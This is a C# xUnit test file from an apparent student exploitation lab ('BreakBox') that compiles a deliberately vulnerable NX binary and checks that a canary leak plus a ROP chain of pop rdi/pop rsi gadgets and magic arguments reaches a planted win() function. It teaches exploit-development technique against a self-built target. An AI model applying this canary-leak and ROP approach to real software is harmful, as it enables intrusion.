// BreakBox. Written by Max-Anton Horvat. Complex Software Systems (S6).
// Signature 0x4D414836 = "MAH6" in ASCII (my initials + semester 6). I wrote this.

using System.Linq;
using Xunit;
using BreakBox.Forge;

namespace BreakBox.Forge.Tests;

// The honest proof of Phase 3: with the canary AND a non-executable stack, a straight return is no
// longer enough, and win() only pays out for two per-seed magic arguments. The exploit must leak the
// canary (as in Phase 2) and then drive a ROP chain that loads rdi and rsi with the magics before
// returning into win(). This compiles a real NX binary and runs that exact chain. Linux + binutils only.
public class NxRopIntegrationTests
{
    private static bool NativeHostReady() =>
        OperatingSystem.IsLinux() && NativeTools.Available("gcc", "nm", "objdump");

    [SkippableFact]
    [Trait("native", "gcc")]
    public void A_bare_return_into_win_does_not_pay_out_without_the_magic_arguments()
    {
        Skip.IfNot(NativeHostReady(), "needs a Linux host with gcc + nm + objdump");
        using var work = new TempDir();

        var t = new TargetForge(new GccCompiler()).Build("seed-nx", work.Root, Mitigation.Nx);

        // Leak and replay the canary, but just return straight into win() with no ROP: rdi/rsi hold
        // garbage, so the magic check fails and the flag never prints. This is what forces a ROP chain.
        var reached = Pwn.LeakReplayExploit(t, Pwn.P64(t.WinAddress), attempts: 4);

        Assert.False(reached, "win() must not reveal the flag unless rdi/rsi carry the magic arguments");
    }

    [SkippableFact]
    [Trait("native", "gcc")]
    public void A_rop_chain_setting_the_magic_arguments_reaches_win()
    {
        Skip.IfNot(NativeHostReady(), "needs a Linux host with gcc + nm + objdump");
        using var work = new TempDir();

        var t = new TargetForge(new GccCompiler()).Build("seed-nx", work.Root, Mitigation.Nx);
        Assert.Equal(2, t.GadgetAddresses.Count);     // pop rdi; ret and pop rsi; ret were planted
        Assert.Equal(2, t.WinArgs.Count);

        // pop rdi -> magic1 ; pop rsi -> magic2 ; return into win().
        var chain = Concat(
            Pwn.P64(t.GadgetAddresses[0]), Pwn.P64(t.WinArgs[0]),
            Pwn.P64(t.GadgetAddresses[1]), Pwn.P64(t.WinArgs[1]),
            Pwn.P64(t.WinAddress));

        var won = Pwn.LeakReplayExploit(t, chain);

        Assert.True(won, "the leak-and-ROP exploit should load the magics and reach win()");
    }

    private static byte[] Concat(params byte[][] parts) => parts.SelectMany(p => p).ToArray();
}
